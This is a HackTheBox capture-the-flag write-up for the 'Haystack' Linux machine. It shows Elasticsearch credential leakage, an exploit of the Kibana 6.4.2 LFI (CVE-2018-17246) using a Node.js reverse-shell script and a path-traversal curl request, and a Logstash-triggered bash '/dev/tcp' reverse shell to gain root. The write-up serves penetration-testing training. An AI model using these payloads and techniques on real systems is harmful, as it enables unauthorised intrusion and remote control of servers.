---
title: "Haystack HackTheBox Writeup: Elasticsearch and Kibana Exploitation"
description: >-
  Haystack HackTheBox Easy Linux machine writeup covering ElasticSearch
  Enumeration, Information Leakage, Kibana Enumeration, Kibana Exploitation
  (CVE-2018-17246), with practical enumeration, exploitati
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - linux
  - easy
  - haystack
  - elasticsearch-enumeration
  - information-leakage
  - kibana-enumeration
  - kibana-exploitation-cve-2018-17246
  - abusing-logstash-privilege-escalation
  - penetration-testing
  - privilege-escalation
---

# Haystack

{% embed url="https://app.hackthebox.com/machines/195" %}

{% hint style="warning" %}
**Skills**:

* ElasticSearch Enumeration
* Information Leakage
* Kibana Enumeration
* Kibana Exploitation (CVE-2018-17246)
* Abusing Logstash (Privilege Escalation)
{% endhint %}

## Reconnaissance <a href="#reconnaissance" id="reconnaissance"></a>

**Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.

<figure><img src="../../../.gitbook/assets/image (2336).png" alt="" width="563"><figcaption></figcaption></figure>

**VPN Connectivity Check**

Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/image (2337).png" alt="" width="563"><figcaption></figcaption></figure>

**Open Port Discovery with Nmap:**

Enumerate open ports and export the results to the "allPorts" file in the Nmap directory:

```bash
nmap -p- --open -sS --min-rate 5000 -vvv -Pn -n 10.10.10.115 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (2338).png" alt=""><figcaption></figcaption></figure>

**Open Port Analysis with extractPorts:**

Use the extractPorts function to display open ports in a concise format and copy them to the clipboard (9200)

<figure><img src="../../../.gitbook/assets/image (2339).png" alt="" width="563"><figcaption></figcaption></figure>

Port version scan with Nmap:

Use Nmap to scan service versions and save the output in the "targeted" file:

```bash
nmap -sCV -p22,80,9200 10.10.10.115 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (2340).png" alt=""><figcaption></figcaption></figure>

To resolve domain names into IP addresses via DNS, we insert the domain name associated with its IP address into the `/etc/hosts` file:

<figure><img src="../../../.gitbook/assets/{49FF3A1D-8BE5-41CF-B2AE-BD2D00BE5923}.png" alt="" width="563"><figcaption></figcaption></figure>

## Analysis of Exposed Services

### Port 80 - Information Leakage

**Extracting Metadata with ExifTool**

<figure><img src="../../../.gitbook/assets/image (2341).png" alt="" width="563"><figcaption></figcaption></figure>

By analyzing the image found on the server with `strings`, we discover a base64 encoded string:

`bGEgYWd1amEgZW4gZWwgcGFqYXIgZXMgImNsYXZlIg==`

<figure><img src="../../../.gitbook/assets/image (2348).png" alt=""><figcaption></figcaption></figure>

Once decoded, this string reveals the following message: _"the needle in the haystack is 'key'"_.

<figure><img src="../../../.gitbook/assets/image (2349).png" alt="" width="563"><figcaption></figcaption></figure>

### Elasticsearch - Information Leakage

#### Port 9200 hosts ElasticSearch version 6.4.2.

<figure><img src="../../../.gitbook/assets/image (2346).png" alt="" width="563"><figcaption></figcaption></figure>

{% hint style="info" %}
Elasticsearch is a real-time search and analytics engine used to quickly index and search large volumes of data. It integrates into the ELK stack to provide advanced data visualization and analysis capabilities.
{% endhint %}

<figure><img src="../../../.gitbook/assets/image (2342).png" alt=""><figcaption></figcaption></figure>

By accessing the `/_cat/indices?` URL, we get a list of indices with their UUIDs. To extract the content of an index, we use the following URL:

`http://haystack.htb:9200/<index>/_search?pretty=true&size=1000`

<figure><img src="../../../.gitbook/assets/image (2350).png" alt=""><figcaption></figcaption></figure>

**Data Filtering with Curl**

Using the index `quotes` and filtering on the challenge keyword, relevant information is found:

```bash
curl -s -X GET "http://haystack.htb:9200/quotes/_search?pretty=true&size=1000" | jq | grep -Ei "clave"
```

<figure><img src="../../../.gitbook/assets/image (2351).png" alt=""><figcaption></figcaption></figure>

**Decoding Base64 Encoded Strings**

We get two base64 encoded strings which, when decoded, reveal the identifying information:

```bash
echo -n "cGFzczogc3BhbmlzaC5pcy5rZXk=" | base64 -d; echo
echo -n "dXNlcjogc2VjdXJpdHkg" | base64 -d; echo
```

<figure><img src="../../../.gitbook/assets/image (2347).png" alt=""><figcaption></figcaption></figure>

**User:** `security`/ **Password:** `spanish.is.key`

### SSH connection

With the retrieved credentials, we connect to the target machine via SSH and access the user:

```bash
ssh security@10.10.10.115
```

<figure><img src="../../../.gitbook/assets/image (2352).png" alt=""><figcaption></figcaption></figure>

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/image (2353).png" alt="" width="520"><figcaption></figcaption></figure>

**Once you have access to the Linux server, here are the commands to perform for terminal processing:**

```bash
script /dev/null -c bash
# Ctrl+Z

stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

**This will allow you to work much more efficiently and, above all, more comfortably.**

## Privilege Escalation :

### Kibana (Port Forwarding)

**Step 1: Identifying Open Ports**

First, we observe the open ports internally using the following command:

```bash
netstat -nltp
```

We notice that the port **5601** catches our attention.

<figure><img src="../../../.gitbook/assets/image (1195).png" alt=""><figcaption></figcaption></figure>

By performing a `curl` request on this port, we obtain an HTML page from Kibana:

{% hint style="info" %}
**Kibana** is an out-of-the-box data visualization dashboard software for Elasticsearch
{% endhint %}

<figure><img src="../../../.gitbook/assets/{05AA9A2D-D25F-4DC0-9821-C58BB7E41347}.png" alt=""><figcaption></figcaption></figure>

**Step 2: Port forwarding for access to Kibana**

We will redirect the server's internal port **5601** to our local machine to access it via our browser. This redirection can be done via SSH with the following command:

```bash
ssh -L 5601:127.0.0.1:5601 security@10.10.10.115 -N
```

This redirects the local port 5601 of the target machine to port 5601 of our own machine, allowing direct access

<figure><img src="../../../.gitbook/assets/image (1196).png" alt=""><figcaption></figcaption></figure>

**Step 3: Checking Kibana version**

By accessing `http://localhost:5601/api/status`, we observe the Kibana version number: **6.4.2**. This version is vulnerable to a **Local File Inclusion (LFI)** attack, identified as **CVE-2018-17246**.

<figure><img src="../../../.gitbook/assets/image (1197).png" alt=""><figcaption></figcaption></figure>

### Kibana Exploitation (CVE-2018-17246)

{% embed url="https://github.com/mpgn/CVE-2018-17246" %}

**Step 4: Exploit the vulnerability**

To exploit this vulnerability, we will create a JavaScript file to achieve a reverse shell. In the `/tmp` directory of the target machine, create a file named `rev.js` with the following code:

<pre class="language-javascript"><code class="lang-javascript"><strong>function(){
</strong>    var net = require("net"),
        cp = require("child_process"),
        sh = cp.spawn("/bin/sh", []);
    var client = new net.Socket();
    client.connect(443, "10.10.14.24", function(){
        client.pipe(sh.stdin);
        sh.stdout.pipe(client);
        sh.stderr.pipe(client);
    });
    return /a/; // Prevents the Node.js application form crashing
})();
</code></pre>

This script will establish a connection with your machine on port **443** to open a shell.

**Step 5: Stream redirection to file**

Then redirect the stream to the `/dev/shm/rev.js` file with the following command:

```bash
curl -s -X GET "http://localhost:5601/api/console/api_server?sense_version=@@SENSE_VERSION&apis=../../../../../../.../../../../dev/shm/rev.js"
```

**Step 6: Listen on port for reverse shell**

On your machine, start a listener on port **443** to catch the reverse shell:

```bash
nc -nlvp 443
```

Once logged in, you will have a shell on the target machine, allowing privilege escalation.

<figure><img src="../../../.gitbook/assets/image (1198).png" alt=""><figcaption></figcaption></figure>

## Abusing Logstash

We search for all files accessible with the user `kibana`:

```bash
find / -user kibana 2>/dev/null | grep -vE "usr|var|proc"
```

<figure><img src="../../../.gitbook/assets/image (1190).png" alt="" width="563"><figcaption></figcaption></figure>

By accessing Logstash, we discover three configuration files:

* `filter.conf`
* `input.conf`
* `output.conf`

<figure><img src="../../../.gitbook/assets/image (1191).png" alt=""><figcaption></figcaption></figure>

{% hint style="warning" %}
In summary, Logstash runs a cron job that checks every 10 seconds if a file named `logstash_*` exists in the `/opt/kibana/` directory. If a matching file is found and contains a command with a specific input, in the form:
{% endhint %}

`"message" => "Run/scommand/s:/s+%{GREEDYDATA:command}"`

<figure><img src="../../../.gitbook/assets/image (1192).png" alt=""><figcaption></figcaption></figure>

To exploit this vulnerability, we create a file named `logstash_exec` in the `/opt/kibana/` directory with the following content:

```bash
bash -i >& /dev/tcp/10.10.14.7/4444 0>&1
```

Next, we listen on port 4444, and gain root access.

<figure><img src="../../../.gitbook/assets/image (1193).png" alt=""><figcaption></figcaption></figure>

### Flag root :)

<figure><img src="../../../.gitbook/assets/image (1194).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{9B8FBFCC-DFEE-4913-A59A-DEF636B4E84F}.png" alt="" width="522"><figcaption></figcaption></figure>
